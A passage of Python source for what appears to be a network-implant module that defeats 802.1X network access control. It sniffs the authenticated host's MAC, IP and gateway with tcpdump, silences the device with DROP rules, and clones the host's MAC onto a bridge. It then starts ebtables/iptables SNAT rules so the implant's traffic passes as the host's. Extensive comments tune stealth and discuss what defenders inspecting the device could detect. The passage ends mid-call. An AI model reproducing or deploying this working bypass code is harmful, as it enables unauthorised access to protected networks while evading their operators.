        # three IPv6 SYNs in that measurement were not captured. A
        # host that speaks only IPv6 therefore yields no victim MAC and
        # `discover_hosts` refuses, which is the safe direction and the
        # one this comment can honestly claim.
        r = _run(
            f"timeout {min(self.discovery_timeout, 30)} "
            f"tcpdump -Q in -i {self.downstream} -c 10 -e -nn "
            f"'tcp[13] & 18 == 2'",
            check=False,
        )
        output = r.stdout + r.stderr
        victim = next_hop = None
        next_hop_dests = []
        for line in output.splitlines():
            macs = [mac.lower() for mac in re.findall(
                r"([0-9a-f]{2}(?::[0-9a-f]{2}){5})", line, re.I)]
            if len(macs) < 2:
                continue
            source, destination = macs[0], macs[1]
            if (source in ("ff:ff:ff:ff:ff:ff", self.implant_mac)
                    or _is_group_mac(source)):
                # A group **source** is nobody's frame either, and the
                # guard was on the destination alone: measured, a line
                # with `33:33:00:00:00:16` as the sender came back with
                # that address as the host.
                continue
            if victim is None:
                victim = source
            if source != victim:
                # The host's MAC comes from the first frame it sent;
                # later lines are only read for a next hop, and only
                # the host's own frames can name one.
                continue
            if (destination in ("ff:ff:ff:ff:ff:ff", self.implant_mac,
                                source)
                    or _is_group_mac(destination)):
                continue
            # **The destination this MAC was addressed for**, which is
            # what makes the difference between a router and a peer --
            # and that question is settled in `_discover_via_arp`,
            # against what the MAC claims for itself. A heuristic on the
            # address alone stood here and was unsound: see the second
            # pass there.
            #
            # Ten frames and not one, because the first connection a
            # host makes in a window is as likely to be local as not,
            # and a reader that gives up after it would fall back to
            # the ARP guess far more often than it needs to. `timeout`
            # still bounds the capture.
            addresses = re.findall(
                r"(\d{1,3}(?:\.\d{1,3}){3})\.\d+ > "
                r"(\d{1,3}(?:\.\d{1,3}){3})\.\d+", line)
            if not addresses:
                continue
            # **Every destination this MAC was addressed for**, not just
            # the first. One of the two proofs in `_discover_via_arp` is
            # that the same MAC carried the host's traffic to two or
            # more *distinct* addresses -- a router is the next hop for
            # everything off-segment, a peer only for itself -- and a
            # reader that stopped at the first frame could never see it.
            # The first candidate still wins: the host's own default
            # route produced it.
            if next_hop is None:
                next_hop = destination
            if destination == next_hop:
                dest = addresses[0][1]
                if dest not in next_hop_dests:
                    next_hop_dests.append(dest)
        # **No "any MAC in the output" fallback.** One stood here for
        # "a line shape the pair-wise read does not recognise", and
        # there is no such shape: `tcpdump -e` prints `src > dst` for
        # every frame, so a line with exactly one MAC is not a frame at
        # all. What the fallback did instead was accept what the
        # careful read had just refused -- a group sender's destination,
        # a group address on its own, the destination of a frame this
        # implant sent -- each measured, and each of them a MAC the
        # bridge would then be told to wear. Its removal costs nothing
        # a real capture produces and `discover_hosts` refuses an
        # unknown host, which is the safe direction.
        return victim, next_hop, next_hop_dests

    def _discover_via_arp(self, next_hop: Optional[str] = None,
                          next_hop_dests: Optional[list] = None) -> tuple:
        """Sniff ARP on the bridge to learn gateway and victim IPs.

        `next_hop` and `next_hop_dests` come from
        `_discover_from_a_syn`: the MAC the host addressed, and every
        destination it was addressed for. **Only that MAC can become
        the gateway, and only when the second pass below proves it
        forwards** -- see there. Without a `next_hop` there is no
        candidate and no gateway is reported at all.

        An earlier form of this docstring said "only that MAC's frames
        may set the gateway" while the function's fallback return was
        unfiltered, so the sentence was false and `discover_hosts`
        trusted it: its log said "confirmed by the address that MAC
        claims for itself" because `gw_mac == next_hop`, over a reading
        this same function had logged as *refused*. Measured in one
        run on a real bridge, both lines about the same MAC.

        What the fallback did is worth keeping on record: it took
        whichever sender ARPed last that was not the host, and on an
        access VLAN every workstation's requests are broadcast and
        reach the tap. Measured, with the real router at `10.20.0.1`:
        four real-shaped lines from a switched access VLAN answered
        `gateway_ip 10.20.2.199` -- a workstation. In the same-subnet
        case `ip route replace default via <workstation>` **succeeds**,
        so the rung recorded a take and every packet sent under the
        host's identity went to a desktop's MAC and died.

        **Each address is taken from the frame's *sender*, not from its
        position in the line.** This read `ips_in_line[-1]` for the
        victim and `ips_in_line[0]` for the gateway, and then attributed
        them to whichever MAC appeared anywhere in the same line -- so
        every shape but an ordinary broadcast request poisoned one of
        the two. Measured against real `tcpdump` text from a real
        bridge, with the host at `10.20.3.57` and the gateway at
        `10.20.0.1`:

          * a **Reply** prints `<src> > <dst>, ... Reply <sender-ip>
            is-at <sender-mac>`, so the victim's MAC is the
            *destination* and `ips[-1]` is the replier's address --
            `victim_ip` became the **gateway's**;
          * a **gateway Request** prints `who-has <target> tell
            <sender>`, so `ips[0]` is the target -- `gateway_ip` became
            the **victim's**;
          * an RFC 5227 duplicate-address probe sends `tell 0.0.0.0`,
            and `_is_ipv4("0.0.0.0")` is True, so `victim_ip` became
            `0.0.0.0`.

        The answer measured on that text was
        `victim_ip='0.0.0.0' gateway_ip='10.20.3.57'` -- both wrong.

        **Why that matters more here than anywhere else in this file.**
        Rung 4 is the one-shot irreversible move. With the gateway's
        address as `victim_ip` the sequence puts the **router's** IPv4
        address on an 802.1X port under the authenticated host's MAC and
        sources every packet from it: a duplicate-address conflict with
        the default gateway, which is the loudest event this device can
        produce -- and the channel the rung exists to restore is not
        restored. `status`, the install's log line and
        `trigger.taken(..., started=True)` all recorded it as a success,
        and the one-shot means nothing was left to try. Measured end to
        end on a real bridge with real `dnsmasq`: `br0` carried
        `inet 10.20.0.1/24` and the SNAT rule read
        `--to-source 10.20.0.1:61000-62000`.

        So: the source MAC is `macs_in_line[0]`, because `tcpdump -e`
        prints `src > dst`; the sender's address is `ips[0]` in a Reply
        and `ips[-1]` in a Request; and `0.0.0.0` is refused by name,
        because a probe is not an address claim.
        """
        r = _run(
            f"timeout {min(self.discovery_timeout, 60)} "
            f"tcpdump -i {self.bridge} -c 20 -e -nn arp",
            check=False,
        )
        output = r.stdout + r.stderr

        # What each MAC claims, split by **how** it claimed it: a
        # request's `tell` is the sender's own address, a reply's is
        # whatever that MAC answers for. The second pass needs the
        # difference, because a router doing proxy ARP answers for
        # addresses it does not own.
        owns = {}
        answers_for = {}

        for line in output.splitlines():
            # ARP reply: "aa:bb:cc:dd:ee:ff > 11:22:33:44:55:66, ... is-at aa:bb:cc:dd:ee:ff"
            # ARP request: "aa:bb:cc:dd:ee:ff > ff:ff:ff:ff:ff:ff, ... who-has X.X.X.X tell Y.Y.Y.Y"
            macs_in_line = re.findall(r"([0-9a-f]{2}(?::[0-9a-f]{2}){5})", line, re.I)
            ips_in_line = re.findall(r"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})", line)
            if not macs_in_line or not ips_in_line:
                continue
            source = macs_in_line[0].lower()
            # **The last address is the sender's in both shapes**, and
            # that is a fact about `tcpdump`'s output rather than a
            # convenience: `who-has <target> tell <sender>` ends with
            # the sender, and `Reply <sender-ip> is-at <sender-mac>`
            # carries only **one** address, so its first is also its
            # last. A `" is-at " in line` special case stood here and
            # was dead code -- the mutation that removed it survived,
            # which is how it was found.
            sender = ips_in_line[-1]
            if not _is_ipv4(sender) or sender == "0.0.0.0":
                # A duplicate-address probe claims nothing.
                continue
            # **A request's `tell <x>` is the sender's own address; a
            # reply's is not.** `who-has <target> tell <sender>` can
            # only carry the sender's own address. `Reply <ip> is-at
            # <mac>` carries whatever that MAC is *answering for*, and
            # a router doing proxy ARP answers for addresses it does
            # not own. Keeping one address per MAC -- and the **last**
            # one at that -- conflated the two, and that is how a
            # proxy-ARPing router came back as a peer.
            if " is-at " in line:
                answers_for.setdefault(source, set()).add(sender)
            else:
                owns.setdefault(source, set()).add(sender)

        # ── the host's own address, under the same discipline ──
        #
        # It used to be whichever address the host's last ARP frame
        # carried, reply or request alike. A workstation running a VM
        # bridge or a container runtime proxy-ARPs too, and then one of
        # its replies names an address belonging to something behind
        # it: taken as `victim_ip`, this implant would claim a third
        # machine's address under the host's MAC, which is a
        # duplicate-address conflict nobody asked for and the SNAT
        # rules then rewrite every packet to it.
        #
        # A request's `tell` is its own address by definition, so that
        # comes first. A reply counts only when the whole window shows
        # that MAC answering for **exactly one** address: a machine
        # answering for itself looks like that, a proxying one does not.
        victim_ip = None
        if self.victim_mac:
            mine = sorted(owns.get(self.victim_mac) or set())
            if mine:
                victim_ip = mine[0]
            else:
                answered = sorted(answers_for.get(self.victim_mac) or set())
                if len(answered) == 1:
                    victim_ip = answered[0]
                elif answered:
                    logger.info(
                        "nac_bypass: the host answered ARP for %d different "
                        "addresses and stated none of its own, so which is "
                        "the host's cannot be told from the wire; DHCP is "
                        "asked for an address instead", len(answered))

        # ── second pass: has the wire **proved** a gateway? ──
        #
        # **Proof or nothing. There is no guess left in this method.**
        # Seven rounds of this review found a Critical here, every one
        # of them the same shape: a discriminator that was right for the
        # topologies measured and wrong for the next one found. ARP plus
        # one SYN capture cannot identify a default gateway in general,
        # so this stops trying. What it can do is *prove* one, and
        # whatever it cannot prove it does not report -- `gateway_ip`
        # stays None, `configure_network` takes the DHCP arm, and the
        # server states the router in option 3, which is the only
        # authoritative answer available to this device. If DHCP fails
        # too, `configure_network` answers False and `_run_sequence`
        # tears the sequence down rather than recording a take.
        #
        # The guess this replaces was "whichever sender ARPed last that
        # is not the host". Measured, it put the implant's only default
        # route on a colleague's workstation: 100% packet loss, the
        # one-shot spent, the switch having seen the authenticated
        # host's MAC move, and the restore armed to repeat it at every
        # boot.
        #
        # Two proofs, either sufficient:
        #
        #  1. **It forwarded for more than one destination.** A router
        #     is the next hop for everything off-segment; a peer is the
        #     destination only for traffic to itself. So the same MAC
        #     appearing as the destination of the host's SYNs to two or
        #     more *distinct* addresses is forwarding, and no ARP is
        #     needed to see it.
        #  2. **It owns an address that is none of those it was
        #     addressed for.** A request's `tell <x>` can only be the
        #     sender's own address, so this is read from requests and
        #     never from replies -- which is exactly where the previous
        #     shape failed: a router doing proxy ARP *replies* for the
        #     address it is proxying, and that reply looked like a
        #     peer's claim to its own address. Measured on a real
        #     bridge with `net.ipv4.conf.r0.proxy_arp=1`: the router
        #     sent `Request who-has <host> tell 129.13.5.1` and `Reply
        #     129.13.5.99 is-at <router>`, and keeping the last claim
        #     threw the first away.
        #
        # Anything else is unproven and said so in the log, because an
        # operator reading a DHCP arm needs to know the static one was
        # not merely absent but refused.
        if next_hop is None:
            return None, None, victim_ip
        for_many = len(next_hop_dests or ()) > 1
        own = sorted((owns.get(next_hop) or set())
                     - set(next_hop_dests or ()))
        if for_many:
            # **The address still has to be owned, or there is none.**
            # An `answers_for` fallback stood here and was the same
            # mistake one layer down: a proxy-ARPing router *replies*
            # for addresses it does not own, so taking one of those as
            # the gateway's address installs `default via <an address
            # somewhere else on the network>`. A MAC proven to forward
            # is enough for the L2 rewrite; the L3 address, if the wire
            # does not state it, comes from DHCP.
            logger.info(
                "nac_bypass: %s carried this host's traffic to %d "
                "different destinations, so it forwards -- %s",
                next_hop, len(next_hop_dests),
                ("and it owns %s" % own[0]) if own else
                "and it stated no address of its own, so DHCP is asked "
                "for the route")
            return next_hop, own[0] if own else None, victim_ip
        if own:
            logger.info(
                "nac_bypass: %s owns %s, which is none of the addresses "
                "the host's own SYN was sent to, so it is forwarding "
                "rather than answering for itself", next_hop, own[0])
            return next_hop, own[0], victim_ip
        logger.info(
            "nac_bypass: the wire did not prove %s is a next hop -- it "
            "carried this host's traffic to one address and stated no "
            "address of its own -- so no gateway is reported and DHCP is "
            "asked instead", next_hop)
        return None, None, victim_ip

    # ── Phase 3: active bypass ──

    def _silence_rules(self):
        """The OUTPUT drops, as `(command, spec)`, in install order.

        **The bridge is in this list, and for a round it was not.**
        The four rules named the two member ports only -- and a member
        port holds no address and no route, so nothing the implant
        *originates* leaves by one: the routing table picks the bridge.
        Measured on a real kernel in exactly the state between
        `_go_silent` and `_go_live`, with the bridge wearing the
        authenticated host's MAC: **0% packet loss**, all four counters
        at `pcnt=0`, and the capture on the switch-facing port holding
        an ARP request and an MLD report **sent under the host's MAC**.
        A second identity on an 802.1X port is this file's own
        definition of a NAC violation, produced during the one step
        whose guard exists to prevent it.

        The member ports stay, and the reason given for them was
        **wrong**: it said "a raw socket bound to one is not covered by
        the bridge's rule", and an `AF_PACKET` socket bypasses
        netfilter altogether, so the member-port rules do not cover
        that case either -- measured, two frames from a raw socket on
        the upstream port left the device with all three `iptables`
        OUTPUT counters at zero. Nothing in `iptables` can stop an
        `AF_PACKET` send; that is a residual of this window, named
        here rather than claimed away. What the member-port rules
        really cover is a socket bound to a member port *by address* --
        which an operator can create and this implant does not -- and
        they cost one comparison each.

        `ip6tables` is asked for **all three** devices, not the bridge
        alone: the leak the capture caught was half IPv6, and the
        member ports keep their own `fe80::` link-local address while
        enslaved -- measured, both of them -- so the kernel emits MLD
        and neighbour solicitations there too. A build with no
        `ip6tables` loses those rules and nothing else, because
        `_run_quiet` swallows it; that is named rather than assumed
        away.

        Every one of these is deleted by *spec* in `_go_live`, and a
        spec matches an operator's identical rule as readily as this
        implant's -- see there for why that is left as a residual rather
        than guarded by a flag.
        """
        rules = []
        for command in ("arptables", "iptables", "ip6tables"):
            for device in (self.upstream, self.downstream, self.bridge):
                rules.append((command, f"OUTPUT -o {device} -j DROP"))
        return rules

    def _go_silent(self):
        """Drop what this implant originates while the rules go in."""
        logger.info("Going silent — dropping all OUTPUT traffic")
        for command, spec in self._silence_rules():
            _run_quiet(f"{command} -A {spec}")

    def _go_live(self):
        """Remove the OUTPUT DROP rules to re-enable traffic.

        **Only what `_go_silent` put in.** `iptables -D` removes the
        *first* rule matching the spec, whoever added it -- so a
        teardown that had installed nothing took an operator's own `-A
        OUTPUT -o <iface> -j DROP` off the device. Measured. Reachable
        on every shutdown of a `nac_bypass`-enabled build whose
        discovery failed, which is this file's documented common case
        and is often *why* the port went quiet: `main.py` appends the
        component and `_stop_each` calls `stop()` regardless. This is
        `_own_nat_rules`' ruling -- name what you installed and delete
        that -- applied to the six NAT rules and not to these four.

        **And it is not guarded, which is a measured trade and not an
        oversight.** An in-memory ledger would be wrong in the worse
        direction: `stop()` is reached on a *fresh* object after a
        restart, where the flag is False while rules a previous process
        installed are still in the kernel -- so a guard would leave this
        implant's own egress dropped on the bridge and both member
        interfaces across exactly
        the restart that was meant to recover it. `iptables` has no way
        to say who added a rule, so there is no precise answer; this
        file's own order of harms settles it, two screens down: "The
        downstream host losing EAPOL forwarding is bad; the implant
        losing its own egress with no way back is worse."

        The residual is therefore: a teardown that installed nothing
        removes the **first** `-A OUTPUT -o <iface> -j DROP` matching
        each of these four specs, whoever added it. The interfaces are
        this implant's own tap ports, so an operator's identical rule on
        one of them is the case, and `docs/WAY_OUT.md` lists it.
        """
        logger.info("Going live — removing OUTPUT DROP rules")
        for command, spec in self._silence_rules():
            _run_quiet(f"{command} -D {spec}")

    def _routes_a_default_through(self, gateway: str) -> bool:
        """Whether the main table still has a default via `gateway`.

        **The question an exit status cannot answer.** `ip route del`
        returns non-zero both for "I refused" and for "there was
        nothing there", and `ip route replace` makes the second case
        the *normal* one for any gateway but the newest -- measured on
        a real bridge, where the del of a superseded default answers
        "RTNETLINK answers: No such process". A teardown that recorded
        residue from that status claimed a route nobody had, which is
        the ledger lying in the direction that never converges.

        **Unfiltered, like `_displaced_routes`, and for the two reasons
        that function's docstring already gives.** The first version of
        this read `ip route show default dev <bridge>` and then asked
        `_route_through` for the device -- and a `dev`-filtered read
        **does not print the `dev` token**, because the device is the
        filter, so the device test failed on every line the command can
        produce and the function could only ever answer `False`.
        Measured: `ip route show default dev br0` prints
        `default via 10.77.0.10`, while `ip -4 route show default`
        prints `default via 10.77.0.10 dev br0`. The same read also
        cannot see a multipath route at all -- measured, it printed
        nothing for a default whose legs are on `dummy0` and `br0`.
        Both facts are stated as measured in `_displaced_routes` ten
        screens above, which is why that function reads
        `ip route show table all` unfiltered.

        `check=False`, because `_run` defaults to `check=True` and
        raises: a missing bridge made this propagate out of `stop()`
        past every remaining step -- the host's address, the sysctls,
        the MAC restore, the bounce and the replay -- and the operator
        got "failed" with an **empty** `_teardown_left`. Measured:
        `ip route show default dev nosuchdev` exits 1. With the raise
        gone the "unknown is not absent" branch below is reachable,
        which it was not before.

        Read through `_route_entries`, so a multipath default is one
        spec rather than a head line and some orphaned legs, and
        matched on the **whole** spec: slicing at the first ` dev `
        made a multipath default whose bridge leg is not first read as
        absent. `_route_through` compares the device as a device and
        not as text, because `dev br0` and `dev br01` are two devices.
        """
        found = []
        for family in ("-4", "-6"):
            done = _run("ip %s route show default" % family, check=False)
            if done is None or done.returncode != 0:
                # **Unknown is not absent.** A reading that failed must
                # not be reported as "the route is gone": the whole
                # point of this ledger is that it never claims more
                # than it knows.
                logger.warning(
                    "nac_bypass: the main table could not be read back "
                    "(%s), so whether the default via %s is still there "
                    "cannot be said; it is recorded as left",
                    family, gateway)
                return True
            found.extend(_route_entries(done.stdout or ""))
        for spec in found:
            # **A token comparison.** `"via %s" % gateway` as a
            # substring is a *prefix* match: `via 10.77.0.1` is in
            # `via 10.77.0.10`, so an operator's own default through a
            # neighbouring address made this rung's route read as still
            # present, and the teardown recorded residue that was not
            # there and never converged. Measured.
            words = spec.split()
            for index, token in enumerate(words[:-1]):
                if token == "via" and words[index + 1] == gateway \
                        and _route_through(spec, (self.bridge,)):
                    return True
        return False

    def _adopt_displaced(self, where):
        """Merge the routes through the bridge into the ledger.

        **The one reader of "is this route mine".** This merge happens
        at three places -- `apply_rewrite_rules`, `configure_network`
        and `stop()` -- and the filter was delivered to `stop()` alone.
        Reproduced on a real bridge in a privileged container, two
        climbs with different gateways: `apply_rewrite_rules` adopted
        `default via <this rung's gateway> dev br0` as the operator's,
        the teardown replayed it **after** the host's own, and since
        `ip route replace` makes the last default win the table ended on
        the victim's gateway with the host's default gone -- every later
        stop repeating it, so the teardown could never converge. That is
        word for word the harm the comment in `stop()` describes about
        the site that *was* fixed.

        `_displaced_routes` has no "is this mine" filter of its own: it
        reads every default and every route through the bridge, and this
        rung's own `ip route del` runs earlier in `stop()`, so a refusal
        leaves the rung's route in the table for the merge to find.

        Filtered on **every** gateway this object has routed through and
        not only the newest, because the route a refused `del` leaves
        behind is the older one.
        """
        mine = set()
        for gateway in self._routes_taken:
            mine.add("default via %s dev %s" % (gateway, self.bridge))
        if self._route_taken:
            # **And the newest one explicitly.** `_routes_taken` is
            # appended by `configure_network`, so a code path (or a
            # fixture) that set `_route_taken` without going through it
            # would otherwise fall outside the filter. The two readings
            # answer the same thing for an ordinary climb; keeping both
            # means the filter never depends on which of them was
            # written first.
            mine.add("default via %s dev %s"
                     % (self._route_taken, self.bridge))
        for leg in _displaced_routes(self.bridge):
            if leg[1] in mine:
                logger.debug(
                    "nac_bypass: %s is this rung's own route, so it is not "
                    "recorded as displaced (%s)", leg[1], where)
                continue
            if leg not in self._route_displaced:
                self._route_displaced.append(leg)

    def _bridge_mac(self):
        """The bridge's current address as the kernel reports it, or None.

        Read from sysfs rather than parsed out of `ip link`: one file,
        no formatting to follow, and nothing to go wrong on a device
        where `ip` is missing -- which is one of the cases this exists to
        notice.
        """
        try:
            with open("/sys/class/net/%s/address" % self.bridge) as handle:
                return handle.read().strip().lower() or None
        except OSError:
            return None

    def apply_rewrite_rules(self):
        """Set up ebtables + iptables so the implant can originate traffic.

        Returns whether it did. **A bridge that would not take the
        address stops the sequence here**: the read-back below was added
        to keep `_phase` honest, and the rules then went in anyway -- all
        nine of them, including an ebtables SNAT on the switch-facing
        port that matches *because* the rename failed. So the identity
        was taken while the one durable record of that irreversible move
        said it had not been, with the restore path disarmed and the
        one-shot spent. The error message said as much -- "the rewrite
        rules below describe something that did not happen" -- and then
        ran them.
        """
        if not self.victim_mac:
            logger.error("Cannot apply rules without victim MAC")
            return False
        logger.info("Phase 3 — applying L2/L3 rewrite rules")
        self._phase = "spoofing"

        self._go_silent()
        # From here there is something in the tables, so a teardown is
        # not a no-op. Set after `_go_silent` and not before it, because
        # those four DROP rules are the first thing this sequence
        # installs. `_rewrite_attempted` is never cleared -- it answers
        # "was the bridge ever asked" for the rung-4 deadline's record --
        # and `_installed` is cleared by `stop()`, because it answers "is
        # there anything to undo" for the teardown.
        #
        # Moving these lines *above* `_go_silent()` is a mutation no test
        # can kill, and it is recorded here rather than engineered away:
        # `_go_silent` goes through `_run_quiet`, which swallows
        # everything, so it cannot raise -- and nothing observes this
        # object between the two statements. The order is still the right
        # one to write, because the claim the flags make is "something is
        # installed".
        self._rewrite_attempted = True
        self._installed = True

        # Enable bridge-nf-call-iptables so iptables SNAT works on bridged traffic.
        # Write state file so bridge_tap._sync_bridge_nf() preserves this setting.
        #
        # **And remember what it was**, because the teardown wrote 0 --
        # not "what it was" -- so an operator who had it on had it turned
        # off by a rung-4 attempt, including a refused one. Same ruling as
        # `keep_addr_on_down` two screens down: a teardown puts a setting
        # back, it does not choose one.
        self._bridge_nf_was = _sysctl_value("net.bridge.bridge-nf-call-iptables")
        _run_quiet("sysctl -w net.bridge.bridge-nf-call-iptables=1")
        try:
            from pathlib import Path
            Path("/tmp/.raccoon_bridge_nf_state").write_text("1")
        except Exception:
            pass

        # Spoof the bridge MAC to match the victim
        #
        # **The last place a refusal can still be free**, and the reason
        # this check is here as well as twice in `_run_sequence`: nothing
        # below reads `_running`, so a caller that refused while this
        # method was running had the identity taken anyway -- the bridge
        # re-addressed, nine rules in, `dhclient` out under a host
        # nothing priced. The way out's rung 4 refuses from a 1 Hz poller
        # in two places, the restore that finds a different host on the
        # port and the deadline, and `victim_mac` is set immediately
        # before a capture that can end inside one poll period. So the
        # window is the ordinary climb and not a corner.
        if not self._running:
            logger.info(
                "NAC bypass was stopped before the bridge took %s, so no "
                "address was changed and everything this sequence "
                "installed is being torn down", self.victim_mac)
            self.stop()
            return False
        # **And the address the bridge actually has**, read out of sysfs
        # immediately before it is changed, because that is the only
        # thing that can put it back. `stop()` used to write
        # `implant_mac` -- the *upstream NIC's* address -- and a Linux
        # bridge takes the **lowest** of its ports' addresses, so on a
        # device whose downstream NIC is the lower one the teardown
        # invented an address the bridge had never had. On the rung-4
        # refusal path, which never changes the MAC at all, that made the
        # teardown the thing that put a second address on an 802.1X port:
        # this page's own definition of a NAC violation, produced by the
        # refusal meant to avoid one. `_bridge_mac` is the reader round
        # nine added for exactly this fact, and it sat eighty lines above
        # unconsulted.
        self._mac_taken = self._bridge_mac()
        # **And the default route, before the bounce that deletes it.**
        # `ip link set <bridge> down` removes every route whose device is
        # the bridge -- measured -- so reading this in
        # `configure_network`, three commands later, could never hold the
        # one route it exists to put back: it caught an unrelated route
        # through another interface and left the device with no way off
        # the box on every path that does not install a replacement.
        # **Merged, not assigned**, which is the reading
        # `configure_network` three screens down already takes: a legs
        # list the *previous* `stop()` could not replay is the one
        # record of an operator's -- or the host's -- lost default
        # route, and assigning here dropped it, so the next teardown
        # would not even name it. Measured: after a failed stop the
        # ledger held one leg and a second `apply_rewrite_rules` left
        # it empty.
        self._adopt_displaced("apply_rewrite_rules")
        # **And the IPv6 addresses of the bridge and of every device that
        # goes down with it**, which `ip link set <bridge> down` drops:
        # `keep_addr_on_down` defaults to 0, so a static IPv6 management
        # address was gone after one bounce with nothing able to put it
        # back -- the same harm this page names for an `ip addr flush`.
        #
        # **Every device and not only the bridge**, because the reader
        # above exists for exactly that distinction and this line did not
        # use it: a VLAN interface on the bridge goes down with its
        # parent, so `br0.100`'s global address and its connected route
        # were destroyed by one rung-4 attempt -- including a *refused*
        # one, and again at every boot through the restore. Measured on a
        # real kernel. The connected route is deliberately not in the
        # ledger above ("the kernel re-adds it when the address comes
        # back"), and the address did not come back, so nothing could.
        #
        # Set to 1 for the length of the sequence and put back to
        # whatever each one was by `stop()`.
        # **Merged, not assigned** -- the ruling twenty lines above, in
        # this same function, applied to its sibling. A second climb
        # re-reads `keep_addr_on_down` and the first climb has already
        # written 1 there, so an assignment records **this rung's own
        # value as the operator's**: the next stop writes 1 back, `left`
        # is empty, `_teardown_left` is empty and the log says "bridge
        # transparent" over a static IPv6 address on a VLAN child that
        # now survives a link bounce it must not, for good. Measured on
        # a real bridge across two climbs and two stops -- and that is
        # strictly worse than the bug the previous commit fixed, which
        # merely *forgot* the original.
        #
        # `setdefault`, so the first reading of each device wins: it is
        # the only one taken before this rung changed anything.
        self._keep_addr_was = dict(self._keep_addr_was or {})
        for device in _bridge_devices(self.bridge):
            # `None` for a device that is not there, so the string
            # `_GONE` can never be recorded as a value and then written
            # back to the kernel by the restore. `_bridge_devices` lists
            # what exists, so this is the race between that listing and
            # this read rather than the ordinary path.
            reading = _keep_addr_read(device)
            self._keep_addr_was.setdefault(
                device, None if reading == _GONE else reading)
            # **Which of the two `None`s this was.** `_keep_addr_read`
            # answers three things and the ledger above stores two: a
            # device that is `_GONE` and one whose sysctl could not be
            # *read* both land as `None`, and `stop()` opens with `if
            # was is None: continue`. `_GONE` is right to drop -- that
            # is the whole argument the teardown's own comment makes --
            # but a device that is **there** and merely unreadable
            # (`EACCES` under `ProtectKernelTunables`, `EINTR`) may
            # carry this rung's `1`, and dropping it lets the teardown
            # answer "torn down" over a setting it left behind. `_GONE`
            # was introduced to tell those apart and only the second
            # read used it.
            #
            # The discriminator is the **write**, not the read: if the
            # write landed then this rung's `1` is on that device
            # whatever the read could see. The original value is not
            # knowable, so the teardown names it as residue rather than
            # guessing 0 -- the kernel's default is 0 and an operator
            # who had set 1 is not asking this to level it.
            wrote = _keep_addr_write(device, "1")
            if (wrote and reading is None
                    and self._keep_addr_was.get(device) is None):
                self._keep_addr_blind.add(device)
            # **The answer is read**, because if the write did not land
            # the bounce below *will* drop that device's global IPv6
            # addresses and nothing here can put them back: the
            # connected route is deliberately not in the ledger above,
            # on the ground that the kernel re-adds it when the address
            # comes back. An operator who finds an address missing needs
            # this line to know why.
            if not wrote:
                logger.warning(
                    "nac_bypass: %s could not be set, so the bridge going "
                    "down will drop %s's global IPv6 addresses and this "
                    "teardown cannot put them back",
                    _keep_addr_path(device), device)
        _run_quiet(f"ip link set {self.bridge} down")
        _run_quiet(f"ip link set dev {self.bridge} address {self.victim_mac}")
        _run_quiet(f"ip link set {self.bridge} up")
        # **Read back, because every command above is `_run_quiet`**, which
        # discards its exit status: a missing `ip`, a kernel that refuses
        # the address, an interface that would not come up, all of them
        # looked like success. `_phase` was set to "active" before the
        # first of them, and the way out's rung 4 reads that phase as its
        # one durable statement that the switch has seen the MAC move --
        # so it would have recorded an irreversible move that never
        # happened, and armed a restore that re-runs the sequence at
        # every boot with no outage and no arithmetic. The phase becomes
        # "active" only if the kernel agrees.
        if self._bridge_mac() != self.victim_mac:
            logger.error(
                "The bridge's MAC is %s and not %s, so this implant's "
                "traffic would not leave under the host's identity: no "
                "rewrite rule has been applied and everything this "
                "sequence installed is being torn down",
                self._bridge_mac(), self.victim_mac)
            # `stop` and nothing else: it ends with `_go_live`, so output
            # stays dropped for the whole teardown -- `_go_silent` exists
            # to keep traffic off the wire "while rewrite rules are being
            # configured", and `stop` restores this implant's own MAC
            # before letting anything out again. Going live first would
            # have let traffic leave under the host's address while the
            # record says the take failed.
            #
            # The `_go_live` used to be here, beside this call, which
            # left the four filter-table DROP rules behind for every
            # *other* caller of `stop()` -- including the way out's
            # rung-4 teardown, where it meant an implant whose own OUTPUT
            # was dropped on the bridge and both member interfaces
            # for good.
            self.stop()
            return False
        # **`"spoofed"` and not `"active"`.** `main.py:346` reads
        # `_phase == "active"` as "the take worked" and then writes
        # `trigger.taken(..., started=True)` -- the one durable record
        # of the irreversible move, which also arms the restore to
        # re-run the whole sequence at every boot. This line is one
        # phase *before* `configure_network`, whose DHCP arm runs for
        # up to 90 s, so main.py's 1 Hz poll landed inside that window
        # every time: measured in a two-process run, the record was on
        # the disk saying `started: true` **3.9 seconds before**
        # `_run_sequence` logged its own line saying the sequence was
        # "being torn down rather than recorded as a take". The record
        # never changed afterwards.
        #
        # So the two statements are two phases now. This one says the
        # switch has seen the MAC move, which is the irreversible fact
        # and what the deadline path needs; `"active"` is set at the end
        # of `_run_sequence`, once the bridge has an address and a route
        # to use it with, and that is what `main.py` records.
        self._phase = "spoofed"
        # **The one fact a teardown cannot take back, recorded as such.**
        # The switch has now seen a second MAC on the port. `_phase`
        # cannot answer this afterwards -- the refused read-back above
        # and a failed `configure_network` both end at `"idle"` through
        # `stop()` -- and `_rewrite_attempted` cannot either, because it
        # is set before the read-back and so covers both. So the
        # deadline's sentence in `main.py` had one flag for two states
        # and said "the bridge would not take its address, so nothing
        # was rewritten" about a sequence where the MAC *did* move and
        # five rules *were* applied. That sentence is the single durable
        # statement about an irreversible move, read by whoever recovers
        # the device: it sent them looking for nothing, past a
        # port-security latch and a MAC-move event that really happened.
        self._mac_moved = True
        logger.info("Bridge MAC spoofed to %s", self.victim_mac)

        # ── ebtables: L2 MAC rewriting ──
        # **This object's own rules go first, not the table.** `ebtables
        # -t nat -F` here flushed every NAT rule on the device before
        # adding three of its own -- an operator's, or an earlier
        # module's -- which is a side effect nothing records and nothing
        # undoes. Deleting what this object installs is what the flush
        # was actually for: a repeat must not leave two copies.
        #
        # **And `_snat_ip` is set *here*, before the delete.** It was
        # set further down, beside the three `iptables SNAT` rules it
        # names -- which is after this line, so on a fresh object the
        # delete list was missing exactly those three and every climb
        # added another copy. Measured on real `iptables`, one process
        # per climb as `Restart=always` and the rung-4 restore produce
        # them: **3, 6, 9, 12 rules**. A defender who pulls the phone
        # and runs `iptables -t nat -S POSTROUTING` reads this
        # implant's restart count off the table, which is the same harm
        # `enable_eapol_forwarding`'s comment records for its own
        # ACCEPTs; and after more than one climb the teardown removes
        # one copy of each and leaves the rest rewriting every packet
        # to the host's address with this implant's own MAC back on the
        # bridge.
        #
        # Set before the delete and cleared by `configure_network` if it
        # refuses the pair, so it means "what this climb installs or has
        # installed" at every point where something reads it.
        self._snat_ip = self.victim_ip
        self._drop_own_nat_rules()

        # Outgoing from implant: rewrite src MAC to victim's MAC
        _run_quiet(
